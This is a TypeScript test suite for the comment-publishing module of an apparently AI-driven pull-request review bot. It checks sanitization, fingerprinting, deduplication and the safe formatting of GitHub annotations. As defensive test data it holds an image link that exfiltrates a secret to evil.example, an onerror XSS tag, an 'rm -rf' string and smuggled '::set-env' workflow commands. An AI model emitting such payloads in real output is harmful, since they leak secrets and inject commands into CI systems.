import assert from "node:assert/strict";
import { test } from "node:test";
import { parseDiff } from "../src/diff.ts";
import type { ReviewThread } from "../src/github.ts";
import { findingMark, fingerprint, formatAnnotations, formatComment, formatSummary, ownThreads, readState, sanitize, withoutDuplicates } from "../src/publish.ts";
import type { Finding } from "../src/types.ts";

const files = new Map(
  parseDiff(`diff --git a/a.ts b/a.ts\n--- a/a.ts\n+++ b/a.ts\n@@ -1,2 +1,4 @@\n ctx\n+const a = load(id);\n+return a.value;\n end\n`).map((f) => [f.path, f]),
);
const finding = (over: Partial<Finding> = {}): Finding => ({ file: "a.ts", startLine: 2, line: 2, severity: "high", category: "logic", title: "load can return null here", body: "body text long enough", confidence: 0.9, source: "llm", ...over });
const thread = (over: Partial<ReviewThread>): ReviewThread => ({ id: "T1", isResolved: false, isOutdated: false, path: "a.ts", line: 2, originalLine: 2, author: "github-actions[bot]", body: "", commentId: 1, lastAuthor: "github-actions[bot]", lastBody: "", ...over });

test("sanitize removes everything model output could abuse", () => {
  const out = sanitize('Hi @octocat and @org/team, see ![x](https://evil.example/leak?d=SECRET) and [docs](https://evil.example) <img src=x onerror=alert(1)> <!-- micronit:f v1 0000000000000000 --> fixes #12 https://evil.example/a', 500);
  assert.ok(!out.includes("@octocat") && !out.includes("@org/team"), out);
  assert.ok(!out.includes("]("), out);
  assert.ok(!/<img|<!--/.test(out), out);
  assert.ok(!/(^|\s)#12/.test(out), out);
  assert.match(out, /`https:\/\/evil\.example\/a`/);
  assert.ok(!out.includes("leak?d=SECRET"));
  assert.equal(sanitize("user@example.com", 100), "user@example.com");
  assert.equal(sanitize("x".repeat(50), 10).length, 11);
});

test("fingerprint follows the code, not the line number or the wording", () => {
  const moved = new Map(parseDiff(`diff --git a/a.ts b/a.ts\n--- a/a.ts\n+++ b/a.ts\n@@ -1,2 +1,6 @@\n ctx\n+// new\n+// lines\n+const a = load(id);\n+return a.value;\n end\n`).map((f) => [f.path, f]));
  const a = fingerprint(finding(), files);
  assert.equal(a, fingerprint(finding({ line: 4, startLine: 4, title: "completely different words" }), moved));
  assert.notEqual(a, fingerprint(finding({ line: 3, startLine: 3 }), files));
  assert.notEqual(a, fingerprint(finding({ category: "security" }), files));
});

test("comment carries a marker, range and a safely fenced suggestion", () => {
  const c = formatComment(finding({ startLine: 2, line: 3, suggestion: "const a = load(id) ?? fallback;\n```\nsneaky" }), files);
  assert.equal(c.start_line, 2);
  assert.equal(c.line, 3);
  assert.equal(findingMark(c.body), fingerprint(finding({ startLine: 2, line: 3 }), files));
  assert.match(c.body, /^````suggestion\n/m);
  assert.equal(formatComment(finding(), files).start_line, undefined);
});

test("duplicates are dropped; other people's markers are ignored", () => {
  const mark = `<!-- micronit:f v1 ${fingerprint(finding(), files)} -->`;
  const forged = thread({ author: "mallory", body: mark });
  const mine = thread({ body: mark, isResolved: true, line: null });
  assert.deepEqual(ownThreads([forged], "github-actions[bot]"), []);
  assert.equal(withoutDuplicates([finding()], ownThreads([forged], "github-actions[bot]"), files).length, 1);
  // Same fingerprint, even resolved and outdated: a dismissed finding is not raised again.
  assert.equal(withoutDuplicates([finding()], ownThreads([mine], "github-actions[bot]"), files).length, 0);
  // Different fingerprint but an open thread sits on the same lines.
  const near = thread({ body: "<!-- micronit:f v1 aaaaaaaaaaaaaaaa -->", line: 3 });
  assert.equal(withoutDuplicates([finding()], [near], files).length, 0);
  assert.equal(withoutDuplicates([finding()], [{ ...near, isResolved: true }], files).length, 1);
});

test("summary state round-trips and rejects malformed markers", () => {
  const state = { sha: "a".repeat(40), tokens: 1234, runs: 2 };
  const body = formatSummary({ state, posted: 2, openEarlier: 1, resolved: 1, unplaced: [], overflow: [finding()], filesReviewed: 3, filesSkipped: ["big.ts"], incomplete: "budget reached", usage: { inputTokens: 1000, outputTokens: 234, calls: 4 }, providers: ["groq"], incremental: true });
  // A finished run is the base for the next incremental review.
  assert.deepEqual(readState(body), { ...state, base: state.sha });
  // An unfinished run keeps the last finished one as base, or none.
  const partial = (st: object) => readState(formatSummary({ state: st as typeof state, posted: 0, openEarlier: 0, resolved: 0, unplaced: [], overflow: [], filesReviewed: 0, filesSkipped: [], usage: { inputTokens: 0, outputTokens: 0, calls: 0 }, providers: [], incremental: false }));
  assert.deepEqual(partial({ ...state, partial: true, base: "b".repeat(40) }), { ...state, partial: true, base: "b".repeat(40) });
  assert.deepEqual(partial({ ...state, partial: true }), { ...state, partial: true });
  assert.match(body, /2 new findings/);
  assert.match(body, /Review is partial/);
  assert.equal(readState("<!-- micronit:summary v1 bm90IGpzb24= -->"), undefined);
  assert.equal(readState(`<!-- micronit:summary v1 ${Buffer.from('{"sha":"x; rm -rf"}').toString("base64")} -->`), undefined);
  assert.equal(readState("nothing"), undefined);
});

test("annotations cannot smuggle a second workflow command", () => {
  const [line, ...rest] = formatAnnotations([finding({ file: "a,b:c.ts", startLine: 2, line: 3, title: "bad\n::set-env name=X::1", body: "first line\n::add-mask::oops\r\n100% sure" })]);
  assert.equal(rest.length, 0);
  assert.ok(!line!.includes("\n") && !line!.includes("\r"));
  assert.match(line!, /^::error file=a%2Cb%3Ac\.ts,line=2,endLine=3,title=/);
  assert.match(line!, /100%25 sure$/);
  // "::" inside the message is inert: a command is only recognised at the start of a line.
  assert.match(line!, /%0A::add-mask::oops%0D%0A/);
});
